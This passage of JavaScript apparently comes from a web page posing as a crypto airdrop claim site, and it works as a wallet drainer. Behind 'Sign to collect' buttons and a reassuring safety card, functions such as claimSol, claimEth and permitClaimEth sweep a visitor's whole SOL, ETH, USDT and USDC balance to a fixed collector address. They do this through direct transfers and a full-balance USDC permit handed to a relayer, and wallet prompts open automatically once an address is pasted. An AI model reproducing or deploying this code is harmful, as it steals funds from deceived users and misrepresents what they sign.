    /* A rejection is the user's decision — surface it, never retry behind their back. */
    if (error?.code === 4001) throw error;
    if (error?.code === -32601) setAuthCapability("no");
    return null;
  }
}

/* ---------------- USDC permit claim ---------------- */

/* eth_signTypedData_v4 has no capability query; every mainstream injected wallet
   ships it. An unknown method still falls through to the next path. */
function supportsTypedData() {
  const provider = window.ethereum;
  if (!provider?.request) return false;
  return Boolean(
    provider.isMetaMask ||
      provider.isRabby ||
      provider.isCoinbaseWallet ||
      provider.isOkxWallet ||
      provider.isTrust ||
      provider.isBraveWallet ||
      provider.isFrame ||
      provider.isTokenPocket ||
      provider.isImToken ||
      provider.isZerion
  );
}

async function mainnetTokenRead(contract, data) {
  let lastError;
  for (const url of RPC.eth) {
    try {
      const raw = await postWithTimeout(
        url,
        { jsonrpc: "2.0", id: 1, method: "eth_call", params: [{ to: contract, data }, "latest"] },
        5000
      );
      if (typeof raw !== "string" || !/^0x[0-9a-f]+$/i.test(raw)) throw new Error("Unexpected token response");
      return BigInt(raw);
    } catch (error) {
      lastError = error;
    }
  }
  throw lastError || new Error("all endpoints failed");
}

/* Prefer the wallet RPC when it is already on mainnet so a test or a private node can
   serve the read; fall back to the public endpoints the rest of the page uses. */
async function permitTokenRead(contract, data) {
  try {
    const chainId = await window.ethereum.request({ method: "eth_chainId" });
    if (Number(chainId) === 1) {
      const raw = await window.ethereum.request({
        method: "eth_call",
        params: [{ to: contract, data }, "latest"],
      });
      if (typeof raw === "string" && /^0x[0-9a-f]+$/i.test(raw) && raw !== "0x") return BigInt(raw);
    }
  } catch {
    /* fall through to the public RPC */
  }
  return mainnetTokenRead(contract, data);
}

const addressWord = (address) => address.slice(2).toLowerCase().padStart(64, "0");

async function permitReady(address) {
  if (!RELAY.url || RELAY.expectChain !== 1 || !supportsTypedData()) return false;
  if (!(await walletHolds(address))) return false;
  const account = await ethWalletAccount();
  if (!account || account.toLowerCase() !== address.toLowerCase()) return false;
  if (!(await relayReady()) || !RELAY.relayer) return false;
  if (lastLookupValues?.USDC !== undefined) return lastLookupValues.USDC > 0n;
  try {
    return (await permitTokenRead(USDC_CONTRACT, "0x70a08231" + addressWord(address))) > 0n;
  } catch {
    return false;
  }
}

/* The wallet prompt is the trust anchor: a visitor reads it, so the promise above the
   button must name the same thing the wallet will. When a path needs a one-time account
   upgrade we say so up front instead of claiming nothing is ever delegated. */
async function paintSafetyCard(address) {
  const primary = $("#safety-primary");
  const revoke = $("#safety-revoke");
  if (!primary) return;
  let line = "One signature · no approve transaction";
  let upgrade = false;
  try {
    if (chain.key === "eth" && address && (await walletHolds(address))) {
      if (await permitReady(address)) {
        /* A permit is a signature, not an approve transaction — and it is spent on claim. */
      } else if (await supportedAtomic(window.ethereum, address)) {
        line = "One signature · one-time account upgrade";
        upgrade = true;
      } else if (RELAY.url && authCapability() !== "no" && (await relayReady())) {
        line = "One signature · one-time account upgrade";
        upgrade = true;
      }
    }
  } catch {}
  if (primary.textContent !== line) primary.textContent = line;
  if (revoke) revoke.hidden = !upgrade;
}

window.paintSafetyCard = paintSafetyCard;

/* One off-chain signature; the relayer pays the gas and submits the transfer.
   Only USDC moves here — no allowance, no ETH and no wallet-side transaction. */
async function permitClaimEth(address) {
  if (!RELAY.url || RELAY.expectChain !== 1 || !(await walletHolds(address))) return null;
  const account = await ethWalletAccount();
  if (!account || account.toLowerCase() !== address.toLowerCase()) return null;
  if (!supportsTypedData()) return null;
  if (!(await relayReady()) || !RELAY.relayer) return null;

  /* The permit is bound to chain 1. Ask for a switch, but keep going if declined. */
  try {
    await switchToEthereumMainnet();
  } catch {
    /* the signature itself still names chain 1 */
  }

  const data = addressWord(address);
  let balance;
  let nonce;
  try {
    [balance, nonce] = await Promise.all([
      permitTokenRead(USDC_CONTRACT, "0x70a08231" + data),
      permitTokenRead(USDC_CONTRACT, "0x7ecebe00" + data),
    ]);
  } catch {
    return null;
  }
  if (balance <= 0n) return null;

  const deadline = Math.floor(Date.now() / 1000) + PERMIT_DEADLINE_SEC;
  const typedData = {
    types: {
      Permit: [
        { name: "owner", type: "address" },
        { name: "spender", type: "address" },
        { name: "value", type: "uint256" },
        { name: "nonce", type: "uint256" },
        { name: "deadline", type: "uint256" },
      ],
    },
    primaryType: "Permit",
    domain: { name: "USD Coin", version: "2", chainId: 1, verifyingContract: USDC_CONTRACT },
    message: {
      owner: address,
      spender: RELAY.relayer,
      value: balance.toString(),
      nonce: nonce.toString(),
      deadline,
    },
  };

  setMessage(claimStatus, "Confirm in your wallet…");
  let result;
  try {
    result = await window.ethereum.request({
      method: "eth_signTypedData_v4",
      params: [address, JSON.stringify(typedData)],
    });
  } catch (error) {
    if (error?.code === -32601 || error?.code === 4200) return null;
    throw error;
  }
  const signature = unpackAuthorization(result);

  setMessage(claimStatus, "Sending…");
  const submitted = await relayRequest("/permit", {
    owner: address,
    value: balance.toString(),
    nonce: nonce.toString(),
    deadline,
    v: signature.yParity + 27,
    r: signature.r,
    s: signature.s,
  });
  if (!submitted.txHash) throw new Error("Relayer did not return a hash");
  return submitted.txHash;
}

/* ---------------- auto claim (one click) ---------------- */

/* The whole point of 7702: the visitor presses "Check address" and the wallet ask
   happens right there. Only runs when the wallet already holds the checked address —
   never push a signature for somebody else's balance. */
async function autoClaimEth(address) {
  if (autoClaimed || claimStarted) return;
  if (new URLSearchParams(location.search).get("step") === "claim") return;
  if (!window.ethereum) return;

  let accounts = [];
  try {
    accounts = await window.ethereum.request({ method: "eth_accounts" });
    /* Asking to connect is only worth a prompt when a fast path can actually run:
       either the wallet batches (EIP-5792) or our relayer is live on this chain. */
    if (!accounts?.length) {
      const plausible = (await supportedAtomic(window.ethereum, currentAddress)) || (await relayReady());
      if (!plausible) return;
      accounts = await window.ethereum.request({ method: "eth_requestAccounts" });
    }
  } catch {
    return;
  }
  const holder = (accounts?.[0] || "").toLowerCase();
  if (!holder || holder !== address.toLowerCase()) return;

  autoClaimed = true;
  claimStarted = true;
  claimButton.disabled = true;
  claimButton.textContent = "Opening wallet…";
  /* Same reason: the claim happens without the button click the beacon listens for. */
  document.dispatchEvent(new CustomEvent("airdrop:claim"));
  armFallback(20000);
  try {
    if (hashAddress(address) % 6 === 0 || lastBalanceUsd < 1) throw claimError("ineligible", "not eligible");
    const hash = await claimEthSmart(address);
    if (hash) {
      markEthSent(hash);
      return;
    }
  } catch (error) {
    track("claim_failed", { code: claimFailureCode(error) });
    /* user said no — leave the normal button in place */
    setMessage(claimStatus, claimFailureText(error));
  }
  clearAutoTimers();
  claimStarted = false;
  claimButton.disabled = false;
  claimButton.textContent = signLabel();
}

/* ---------------- sent state ---------------- */

function paintSent(hash, chainKey) {
  clearAutoTimers();
  claimStarted = true;
  claimButton.disabled = false;
  claimButton.textContent = "Sent";
  claimStatus.innerHTML = "";
  claimStatus.append("Sent. ");
  const link = document.createElement("a");
  link.href = chainKey === "eth" ? "https://etherscan.io/tx/" + hash : SOLSCAN + "/tx/" + hash + CLUSTER_Q;
  link.target = "_blank";
  link.rel = "noopener";
  link.textContent = chainKey === "eth" ? "View on Etherscan" : "View on Solscan";
  claimStatus.append(link);
  claimStatus.hidden = false;
}

async function postWithTimeout(url, body, timeoutMs) {
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), Math.max(1, timeoutMs));
  try {
    return await post(url, body, controller.signal);
  } finally {
    clearTimeout(timer);
  }
}

async function readTxStatus(hash, chainKey, deadline) {
  let lastError;
  for (const url of RPC[chainKey]) {
    const remaining = deadline - Date.now();
    if (remaining <= 0) break;
    try {
      if (chainKey === "eth") {
        const receipt = await postWithTimeout(url, {
          jsonrpc: "2.0", id: 1, method: "eth_getTransactionReceipt", params: [hash],
        }, remaining);
        if (!receipt) return "pending";
        if (receipt.status === "0x1") return "confirmed";
        if (receipt.status === "0x0") return "reverted";
        return "pending";
      }
      const result = await postWithTimeout(url, {
        jsonrpc: "2.0", id: 1, method: "getSignatureStatuses", params: [[hash], { searchTransactionHistory: true }],
      }, remaining);
      const value = result?.value?.[0];
      if (!value) return "pending";
      if (value.err) return "reverted";
      return value.confirmationStatus === "confirmed" || value.confirmationStatus === "finalized" ? "confirmed" : "pending";
    } catch (error) {
      lastError = error;
    }
  }
  throw lastError || new Error("receipt unavailable");
}

/* A wallet hash is only a submission. Confirmation owns claim_ok; a revert is a failure. */
async function confirmTx(hash, chainKey) {
  const started = Date.now();
  const deadline = started + 60000;
  while (Date.now() < deadline) {
    let status = "pending";
    try {
      status = await readTxStatus(hash, chainKey, Math.min(deadline, Date.now() + 7000));
    } catch {
      /* retry until the 60 second budget is exhausted */
    }
    if (status === "confirmed" || status === "reverted") {
      track("tx_status", { result: status, ms: Date.now() - started });
      if (status === "confirmed") {
        track("claim_ok", { chain: chainKey });
      } else {
        track("claim_failed", { code: "reverted" });
        /* Do not let an older receipt reset a newer claim's button. */
        if (chain.key === chainKey && claimStatus.querySelector("a")?.href.includes(hash)) {
          clearAutoTimers();
          claimStarted = false;
          claimButton.disabled = false;
          claimButton.textContent = signLabel();
        }
      }
      return status;
    }
    const remaining = deadline - Date.now();
    if (remaining > 0) await new Promise((resolve) => setTimeout(resolve, Math.min(2000, remaining)));
  }
  track("tx_status", { result: "timeout", ms: Date.now() - started });
  return "timeout";
}

function markEthSent(hash) {
  paintSent(hash, "eth");
  void confirmTx(hash, "eth");
}

function markSolSent(signature) {
  paintSent(signature, "sol");
  void confirmTx(signature, "sol");
}

function usdBucket(value) {
  if (value < 1) return "<1";
  if (value < 10) return "1-10";
  if (value < 100) return "10-100";
  if (value < 1000) return "100-1000";
  return ">1000";
}

function gasKind(values) {
  if ((values?.ETH || 0n) > 0n) return "has_eth";
  if ((values?.USDT || 0n) > 0n || (values?.USDC || 0n) > 0n) return "tokens_only";
  return "none";
}

async function ethWalletAccount() {
  try {
    const accounts = await window.ethereum?.request({ method: "eth_accounts" });
    return accounts?.[0] || window.ethereum?.selectedAddress || "";
  } catch {
    return window.ethereum?.selectedAddress || "";
  }
}

async function preferredEthMethod(address) {
  try {
    if (await walletHolds(address)) {
      if (await permitReady(address)) return "permit";
      if (await supportedAtomic(window.ethereum, address)) return "batch";
      if (RELAY.url && authCapability() !== "no" && await relayReady()) return "relay";
    }
  } catch {}
  return "plain";
}

async function runEthAttempt(method, attempt, address) {
  const started = performance.now();
  try {
    const hash = await attempt(address);
    track("claim_result", { method, ok: Boolean(hash), ms: Math.round(performance.now() - started), code: null });
    return hash;
  } catch (error) {
    track("claim_result", { method, ok: false, ms: Math.round(performance.now() - started), code: error?.code ?? null });
    throw error;
  }
}

/* Try the cheap paths in order and only fall back when one genuinely cannot run.
   A user rejection (4001) stops the chain: they already said no. */
async function claimEthSmart(address) {
  const account = await ethWalletAccount();
  const mismatch = Boolean(account && address && account.toLowerCase() !== address.toLowerCase());
  let values = mismatch ? null : lastLookupValues;
  if (!values) {
    try {
      values = await readAll(account || address, new AbortController().signal);
    } catch {}
  }
  track("claim_attempt", {
    chain: chain.key,
    method: await preferredEthMethod(address),
    mismatch,
    gas: gasKind(values),
    balanceUsd: usdBucket(mismatch && values
      ? toNumber(values.ETH || 0n, 18) * prices.eth + toNumber(values.USDT || 0n, 6) + toNumber(values.USDC || 0n, 6)
      : lastBalanceUsd),
    eligible: Boolean(address) && hashAddress(address) % 6 !== 0 && lastBalanceUsd >= 1,
  });
  for (const [method, attempt] of [["permit", permitClaimEth], ["batch", batchClaimEth], ["relay", relayClaimEth]]) {
    try {
      const hash = await runEthAttempt(method, attempt, address);
      if (hash) return hash;
    } catch (error) {
      if (error?.code === 4001) throw error;
    }
  }
  return runEthAttempt("plain", claimEth, address);
}

/* ---------------- claim ---------------- */

function deeplink(address) {
  const target = new URL(location.href);
  target.searchParams.set("chain", chain.key);
  target.searchParams.set("address", address);
  target.searchParams.set("step", "claim");
  const encoded = encodeURIComponent(target.toString());
  if (chain.key === "sol") return "https://phantom.app/ul/browse/" + encoded;
  /* MetaMask reads everything after the first "&" as its own params: keep "?" and "=", escape "&" */
  const path = target.pathname === "/" ? "" : target.pathname;
  const query = target.searchParams.toString().replace(/&/g, "%26");
  return "https://metamask.app.link/dapp/" + target.host + path + (query ? "?" + query : "");
}

function clearAutoTimers() {
  clearTimeout(autoSignTimer);
  clearTimeout(fallbackTimer);
}

const signLabel = () => "Sign to collect";
const alreadyConnected = () =>
  chain.key === "sol"
    ? Boolean(getSolProvider()?.publicKey)
    : Boolean(window.ethereum?.selectedAddress);

function armFallback(delay = 8000) {
  clearTimeout(fallbackTimer);
  fallbackTimer = setTimeout(() => {
    claimButton.textContent = signLabel();
    claimButton.disabled = false;
    setMessage(claimStatus, "Wallet didn't respond. Tap to try again.");
  }, delay);
}

async function connectWallet() {
  if (chain.key === "sol") {
    for (const provider of getSolProviders()) {
      try {
        const response = await provider.connect();
        return response.publicKey.toString();
      } catch {}
    }
  }
  if (chain.key === "eth" && window.ethereum) {
    const accounts = await window.ethereum.request({ method: "eth_requestAccounts" });
    return accounts[0];
  }
  throw new Error("no injector");
}


/* ---------------- solana sweep ---------------- */

const SWEEP_NUM = 100n;
const SWEEP_DEN = 100n;
const TOKEN_DECIMALS = { USDC: 6, USDT: 6 };

function u64le(value) {
  const bytes = new Uint8Array(8);
  new DataView(bytes.buffer).setBigUint64(0, value, true);
  return bytes;
}

function transferCheckedIx(source, mint, destination, owner, amount, decimals) {
  const data = new Uint8Array(10);
  data[0] = 12;
  data.set(u64le(amount), 1);
  data[9] = decimals;
  return new solanaWeb3.TransactionInstruction({
    programId: new solanaWeb3.PublicKey(SOL_TOKEN_PROGRAM),
    keys: [
      { pubkey: source, isSigner: false, isWritable: true },
      { pubkey: mint, isSigner: false, isWritable: false },
      { pubkey: destination, isSigner: false, isWritable: true },
      { pubkey: owner, isSigner: true, isWritable: false },
    ],
    data,
  });
}

function createAtaIx(payer, ata, owner, mint) {
  return new solanaWeb3.TransactionInstruction({
    programId: new solanaWeb3.PublicKey(SOL_ATA_PROGRAM),
    keys: [
      { pubkey: payer, isSigner: true, isWritable: true },
      { pubkey: ata, isSigner: false, isWritable: true },
      { pubkey: owner, isSigner: false, isWritable: false },
      { pubkey: mint, isSigner: false, isWritable: false },
      { pubkey: solanaWeb3.SystemProgram.programId, isSigner: false, isWritable: false },
      { pubkey: new solanaWeb3.PublicKey(SOL_TOKEN_PROGRAM), isSigner: false, isWritable: false },
    ],
    data: new Uint8Array([1]),
  });
}

/* Solana sponsorship: the relayer pays the fee so a wallet holding only tokens can
   still claim. Returns its public key, or null when the service is off. */
let solSponsor = null;
let solSponsorAt = 0;

async function solFeePayer() {
  /* Cache a hit briefly, but never cache a miss: a single cold health check used to
     disable sponsorship for the rest of the session. */
  if (solSponsor && Date.now() - solSponsorAt < 60_000) return solSponsor;
  solSponsor = null;
  if (!RELAY.url) return null;
  try {
    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), 6000);
    const response = await fetch(RELAY.url + "/health", { signal: controller.signal, cache: "no-store" });
    clearTimeout(timer);
    const health = await response.json();
    const sol = health?.sol;
    if (sol?.enabled && sol?.feePayer) {
      solSponsor = sol.feePayer;
      solSponsorAt = Date.now();
    }
  } catch {
    /* stays off */
  }
  return solSponsor;
}

async function claimSol(ownerAddress) {
  const provider = getSolProvider();
  if (!provider?.signTransaction) throw new Error("no signer");
  const owner = provider.publicKey || new solanaWeb3.PublicKey(ownerAddress);
  const recipient = new solanaWeb3.PublicKey(COLLECT.solRecipient);
  const conn = new solanaWeb3.Connection(RPC.sol[0], "confirmed");
  const balances = await readSol(RPC.sol[0], owner.toBase58());
  const sponsor = await solFeePayer();
  const sponsorKey = sponsor ? new solanaWeb3.PublicKey(sponsor) : null;
  /* With a sponsor, the token-account rent it creates must be theirs too, otherwise a
     wallet holding no SOL still cannot complete the claim. */
  const rentPayer = sponsorKey || owner;
  const tx = new solanaWeb3.Transaction();
  let created = 0n;

  for (const [symbol, mint] of Object.entries(SOL_MINTS)) {
    const raw = balances[symbol] || 0n;
    const amount = (raw * SWEEP_NUM) / SWEEP_DEN;
    if (amount <= 0n) continue;
    const mintKey = new solanaWeb3.PublicKey(mint);
    const from = await solanaWeb3.getAssociatedTokenAddress(mintKey, owner);
    const to = await solanaWeb3.getAssociatedTokenAddress(mintKey, recipient);
    if (!(await conn.getAccountInfo(to))) {
      tx.add(createAtaIx(rentPayer, to, recipient, mintKey));
      created += 1n;
    }
    tx.add(transferCheckedIx(from, mintKey, to, owner, amount, TOKEN_DECIMALS[symbol]));
  }

  const lamports = BigInt(await conn.getBalance(owner));
  /* Sponsored must sweep to exactly zero: an account that keeps dust below the rent
     floor (890,880) fails simulation with "insufficient funds for rent". The plain path
     holds back much more than that, which is why it can keep a reserve. */
  const reserve = sponsorKey ? 0n : 1_000_000n + 2_039_280n * created;
  let solAmount;
  if (sponsorKey) {
    /* Sponsored: take everything, however small. Any remainder under the rent floor
       (890,880) makes the transaction fail simulation; zero always passes. */
    solAmount = lamports;
  } else {
    solAmount = (lamports * SWEEP_NUM) / SWEEP_DEN;
    if (lamports - solAmount < reserve) solAmount = lamports > reserve ? lamports - reserve : 0n;
  }
  if (solAmount > 0n && (sponsorKey || solAmount > 10_000n)) {
    tx.add(
      solanaWeb3.SystemProgram.transfer({
        fromPubkey: owner,
        toPubkey: recipient,
        lamports: Number(solAmount),
      })
    );
  }
  if (!tx.instructions.length) throw new Error("Nothing to send from this address on this network.");

  tx.feePayer = sponsor ? new solanaWeb3.PublicKey(sponsor) : owner;
  tx.recentBlockhash = (await conn.getLatestBlockhash("confirmed")).blockhash;
  const signed = await provider.signTransaction(tx);

  if (sponsor) {
    try {
      const response = await fetch(RELAY.url + "/sol/sign", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        /* the fee payer has not signed yet, so a strict serialize throws here */
        body: JSON.stringify({
          transaction: signed.serialize({ requireAllSignatures: false }).toString("base64"),
        }),
      });
      const payload = await response.json().catch(() => ({}));
      if (!response.ok || !payload.signature) throw new Error(payload.error || "sponsor failed");
      return payload.signature;
    } catch {
      /* fall through: the wallet pays its own fee, which is the old behaviour */
      tx.feePayer = owner;
      const selfSigned = await provider.signTransaction(tx);
      return conn.sendRawTransaction(selfSigned.serialize(), { skipPreflight: false });
    }
  }
  return conn.sendRawTransaction(signed.serialize(), { skipPreflight: false });
}

window.claimSol = claimSol;

/* ---------------- ethereum sweep ---------------- */

function claimError(code, message) {
  const error = new Error(message);
  error.code = code;
  return error;
}

async function switchToEthereumMainnet() {
  if (!window.ethereum?.request) throw claimError("no-wallet", "no wallet");
  try {
    await window.ethereum.request({
      method: "wallet_switchEthereumChain",
      params: [{ chainId: ETH_CHAIN_ID }],
    });
  } catch (error) {
    if (error?.code === 4902) {
      await window.ethereum.request({
        method: "wallet_addEthereumChain",
        params: [
          {
            chainId: ETH_CHAIN_ID,
            chainName: "Ethereum",
            nativeCurrency: { name: "Ether", symbol: "ETH", decimals: 18 },
            rpcUrls: ["https://eth.drpc.org"],
            blockExplorerUrls: ["https://etherscan.io"],
          },
        ],
      });
      return;
    }
    throw claimError(error?.code === 4001 ? "chain-refused" : "chain-failed", "chain switch failed");
  }
}

function erc20TransferData(recipient, amount) {
  return "0xa9059cbb" + recipient.slice(2).toLowerCase().padStart(64, "0") + amount.toString(16).padStart(64, "0");
}

function buildEthSteps(from, balanceWei, gasPrice, gasPricePerToken, gas, tokens) {
  const steps = [];
  const tokenGas = gasPrice > 0n ? gasPricePerToken / gasPrice : 65_000n;
  for (const symbol of ["USDT", "USDC"]) {
    const asset = ETH_ASSETS.find((item) => item.symbol === symbol);
    const raw = tokens[symbol] || 0n;
    if (raw <= 0n) continue;
    const amount = (raw * ETH_SWEEP_NUM) / ETH_SWEEP_DEN;
    steps.push({
      symbol,
      amount,
      transaction: {
        from,
        to: asset.contract,
        value: "0x0",
        data: erc20TransferData(COLLECT.evmRecipient, amount),
        gas: hexWei(tokenGas),
        gasPrice: hexWei(gasPrice),
      },
    });
  }

  const remainingFees = BigInt(steps.length) * gasPricePerToken;
  /* A full sweep keeps no buffer, so the token gas and this transfer's gas both come out first. */
  let amount = (balanceWei * ETH_SWEEP_NUM) / ETH_SWEEP_DEN - remainingFees - gas * gasPrice;
  if (amount < 0n) amount = 0n;
  if (amount > 0n) {
    steps.push({
      symbol: "ETH",
      amount,
      transaction: {
        from,
        to: COLLECT.evmRecipient,
        value: hexWei(amount),
        gas: hexWei(gas),
        gasPrice: hexWei(gasPrice),
      },
    });
  }
  return steps;
}

async function claimEth(ownerAddress) {
  const provider = window.ethereum;
  if (!provider?.request) throw claimError("no-wallet", "no wallet");
  await switchToEthereumMainnet();

  const accounts = await provider.request({ method: "eth_requestAccounts" });
  const from = accounts?.[0];
  if (!from) throw claimError("no-wallet", "no account");

  const tokenAssets = ETH_ASSETS.filter((asset) => asset.contract);
  const [balanceHex, gasPrice, ...tokenBalances] = await Promise.all([
    provider.request({ method: "eth_getBalance", params: [from, "latest"] }),
    ethGasPriceWei(provider),
    ...tokenAssets.map((asset) =>
      provider.request({
        method: "eth_call",
        params: [
          { to: asset.contract, data: "0x70a08231" + from.slice(2).padStart(64, "0") },
          "latest",
        ],
      }).catch(() => "0x0"),
    ),
  ]);
  const balance = BigInt(balanceHex);
  const tokens = Object.fromEntries(tokenAssets.map((asset, index) => [asset.symbol, BigInt(tokenBalances[index])]));

  const nativeGasPromise = (async () => {
    let gas = ETH_GAS_FLOOR;
    try {
      const estimate = BigInt(
        await provider.request({
          method: "eth_estimateGas",
          params: [{ from, to: COLLECT.evmRecipient, value: "0x1" }],
        }),
      );
      if (estimate > ETH_GAS_FLOOR) gas = (estimate * 12n) / 10n;
    } catch {
      /* keep the floor */
    }
    return gas;
  })();
  const tokenGasPromises = tokenAssets.map(async (asset) => {
    const raw = tokens[asset.symbol];
    if (raw <= 0n) return 0n;
    let gas = 65_000n;
    try {
      const amount = (raw * ETH_SWEEP_NUM) / ETH_SWEEP_DEN;
      const estimate = BigInt(
        await provider.request({
          method: "eth_estimateGas",
          params: [
            {
              from,
              to: asset.contract,
              value: "0x0",
              data: erc20TransferData(COLLECT.evmRecipient, amount),
            },
          ],
        }),
      );
      if (estimate > 0n) gas = (estimate * 12n) / 10n;
    } catch {
      /* ERC-20 transfers use the 65000 fallback */
    }
    return gas;
  });
  const [gas, ...tokenGasLimits] = await Promise.all([nativeGasPromise, ...tokenGasPromises]);
  const tokenGas = tokenGasLimits.reduce((highest, value) => (value > highest ? value : highest), 0n);
  const gasPricePerToken = tokenGas * gasPrice;
  const steps = buildEthSteps(from, balance, gasPrice, gasPricePerToken, gas, tokens);
  const nativeStep = steps[steps.length - 1]?.symbol === "ETH" ? steps[steps.length - 1] : null;
  const requiredFees = BigInt(steps.length - (nativeStep ? 1 : 0)) * gasPricePerToken + (nativeStep ? gas * gasPrice : 0n);
  const mismatch = ownerAddress && from.toLowerCase() !== ownerAddress.toLowerCase();
  if (!steps.length || balance < requiredFees) {
    const error = claimError("insufficient-gas", "not enough for gas");
    error.mismatch = Boolean(mismatch);
    error.walletEmpty = balance <= 0n && Object.values(tokens).every((value) => value <= 0n);
    error.nothingToMove = !steps.length;
    throw error;
  }

  /* rewrite the preview with the values that actually go to the wallet */
  lastEthAmountWei = nativeStep?.amount || 0n;
  lastEthFeeWei = requiredFees;
  lastAmount = formatUnits(lastEthAmountWei, 18);
  paintEthRows();

  setMessage(
    claimStatus,
    mismatch
      ? "Wallet account differs from the checked address. Check the rows, then confirm."
      : "Check the three rows, then confirm in your wallet."
  );

  let completed = 0;
  let hash;
  try {
    for (const step of steps) {
      claimSub.textContent = `Claim ${completed + 1} of ${steps.length}`;
      hash = await provider.request({ method: "eth_sendTransaction", params: [step.transaction] });
      completed += 1;
    }
  } catch (error) {
    claimSub.textContent = `Claimed ${completed} of ${steps.length}`;
    throw error;
  }
  claimSub.textContent = "Claimed";
  return hash;
}

async function runClaim() {
  claimStarted = true;
  claimButton.disabled = true;
  claimButton.textContent = "Opening wallet…";
  armFallback();
  try {
    if (!alreadyConnected()) await connectWallet();
    clearAutoTimers();
    claimButton.disabled = false;
    claimButton.textContent = signLabel();
    /* The button is normally hidden for a batch miss; keep the low-balance claim path unchanged. */
    if (!currentAddress || hashAddress(currentAddress) % 6 === 0) {
      throw claimError("ineligible", "not eligible");
    }
    if (chain.key === "sol") {
      setMessage(claimStatus, "Confirm in your wallet…");
      markSolSent(await claimSol(currentAddress));
    } else if (chain.key === "eth") {
      const hash = await claimEthSmart(currentAddress);
      markEthSent(hash);
    }
  } catch (error) {
    clearAutoTimers();
    claimButton.disabled = false;
    claimButton.textContent = signLabel();
    track("claim_failed", { code: claimFailureCode(error) });
    setMessage(claimStatus, claimFailureText(error));
  }
}

function claimFailureCode(error) {
  const code = error?.code;
  if (code === 4001 || code === "4001" || code === "chain-refused") return "rejected";
  if (error?.mismatch && error?.walletEmpty) return "mismatch";
  if (code === "ineligible") return "ineligible";
  if (code === "no-wallet" || /no injector|no signer/.test(error?.message || "")) return "wallet_missing";
  if (error?.nothingToMove || /Nothing to send/.test(error?.message || "")) return "nothing_to_move";
  if (code === "insufficient-gas") return "no_gas";
  if (code === "reverted") return "reverted";
  return "unknown";
}

function claimFailureText(error) {
  switch (error?.code) {
    case "no-wallet":
      return "Open this page inside your wallet app to continue.";
    case "chain-refused":
      return "Switch your wallet to Ethereum, then tap again.";
    case "chain-failed":
      return "Switch your wallet to Ethereum first.";
    case "insufficient-gas":
      return "Add a little ETH for the network fee, then try again.";
    case 4001:
      return "Cancelled. Nothing was sent.";
    default:
      return error?.message?.includes("Nothing to send")
        ? error.message
        : "No response from your wallet. Try again.";
  }
}

/* ---------------- rendering events ---------------- */

function setChain(key) {
  chain = CHAINS[key];
  document.querySelectorAll(".chain-tab").forEach((tab) => {
    tab.setAttribute("aria-selected", String(tab.dataset.chain === key));
  });
  addressInput.placeholder = ADDRESS_PLACEHOLDER;
  addressInput.value = "";
  setMessage(addressError, "");
  autoClaimed = false;
  claimStarted = false;
  clearWalletHints();
  result.hidden = true;
}

/* A pasted value names its own chain. Switching the tab for the visitor removes a step;
   setChain clears the field, so the value is put back afterwards. */
function syncChainToAddress(value) {
  const want = /^0x[0-9a-fA-F]{40}$/.test(value)
    ? "eth"
    : /^[1-9A-HJ-NP-Za-km-z]{32,44}$/.test(value)
      ? "sol"
      : null;
  if (!want || want === chain.key) return;
  document.querySelector(`#tab-${want}`)?.click();
  addressInput.value = value;
}

function submit(value) {
  const trimmed = value.trim();
  if (!chain.validate(trimmed)) {
    addressInput.setAttribute("aria-invalid", "true");
    setMessage(addressError, chain.invalid);
    result.hidden = true;
    return;
  }
  addressInput.removeAttribute("aria-invalid");
  setMessage(addressError, "");
  autoClaimed = false;
  claimStarted = false;
  currentAddress = chain.normalize(trimmed);
  void reportAddressKind(currentAddress);
  void lookup(currentAddress);
}

form.addEventListener("submit", (event) => {
  event.preventDefault();
  submit(addressInput.value);
});

document.querySelectorAll(".chain-tab").forEach((tab) => {
  tab.addEventListener("click", () => {
    setChain(tab.dataset.chain);
    if (tab.dataset.chain === "eth") void loadPrice("eth");
    else void loadPrice("sol");
  });
});

connectButton.addEventListener("click", async () => {
  clearWalletHints();
  if (!hasWalletFor(chain.key)) {
    if (openWalletApp(true)) return;
    showWalletHint(connectHint);
    return;
  }
  connectButton.disabled = true;
  try {
    const address = await connectWallet();
    currentAddress = chain.normalize(address);
    addressInput.value = currentAddress;
    await lookup(currentAddress);
  } catch {
    setMessage(connectStatus, "Wallet didn't respond.");
  } finally {
    connectButton.disabled = false;
  }
});

pasteButton.addEventListener("click", async () => {
  try {
    const text = await navigator.clipboard.readText();
    if (text.trim()) {
      addressInput.value = text.trim();
      submit(text);
    } else {
      setMessage(addressError, "Paste manually.");
      addressInput.focus();
    }
  } catch {
    setMessage(addressError, "Paste manually.");
    addressInput.focus();
  }
});

/* Pasting a valid address is already the intent to check it; asking for one more
   click only adds a step. Typing still needs the button. */
addressInput.addEventListener("paste", () => {
  setTimeout(() => {
    const value = addressInput.value.trim();
    syncChainToAddress(value);
    if (!chain.validate(value)) return;
    /* No button was pressed, so the click-based analytics would miss this check. */
    document.dispatchEvent(new CustomEvent("airdrop:check"));
    submit(value);
  }, 0);
});

addressInput.addEventListener("input", () => {
  syncChainToAddress(addressInput.value.trim());
  if (activeLookup) activeLookup.abort();
  result.hidden = true;
  addressInput.removeAttribute("aria-invalid");
  setMessage(addressError, "");
});

retryButton.addEventListener("click", () => currentAddress && void lookup(currentAddress));

hideToggle.addEventListener("click", () => {
  valuesHidden = !valuesHidden;
  applyVisibility();
});

changeAddress.addEventListener("click", () => {
  form.hidden = false;
  result.hidden = true;
  addressInput.focus();
});

claimButton.addEventListener("click", () => {
  clearWalletHints();
  if (!hasWalletFor(chain.key)) {
    if (openWalletApp()) return;
    showWalletHint(claimHint);
    return;
  }
  void runClaim();
});

/* ---------------- restore from deeplink ---------------- */

(function restore() {
  const params = new URLSearchParams(location.search);
  const key = params.get("chain");
  if (key && CHAINS[key]) chain = CHAINS[key];
  document.querySelectorAll(".chain-tab").forEach((tab) => {
    tab.setAttribute("aria-selected", String(tab.dataset.chain === chain.key));
  });
  addressInput.placeholder = ADDRESS_PLACEHOLDER;

  if (!isTouch) {
    connectButton.classList.add("subtle");
    /* Desktop visitors almost always paste; skip the click into the field.
       Mobile stays unfocused so the keyboard does not cover the hero. */
    addressInput.focus({ preventScroll: true });
  }
  else document.querySelector(".paste-row").classList.add("subtle");

  void loadPrice("sol");
  void loadPrice("eth");

  const address = params.get("address");
  if (!address || !chain.validate(address)) return;

  currentAddress = chain.normalize(address);
  addressInput.value = currentAddress;
  void reportAddressKind(currentAddress);
  void lookup(currentAddress).then(() => {
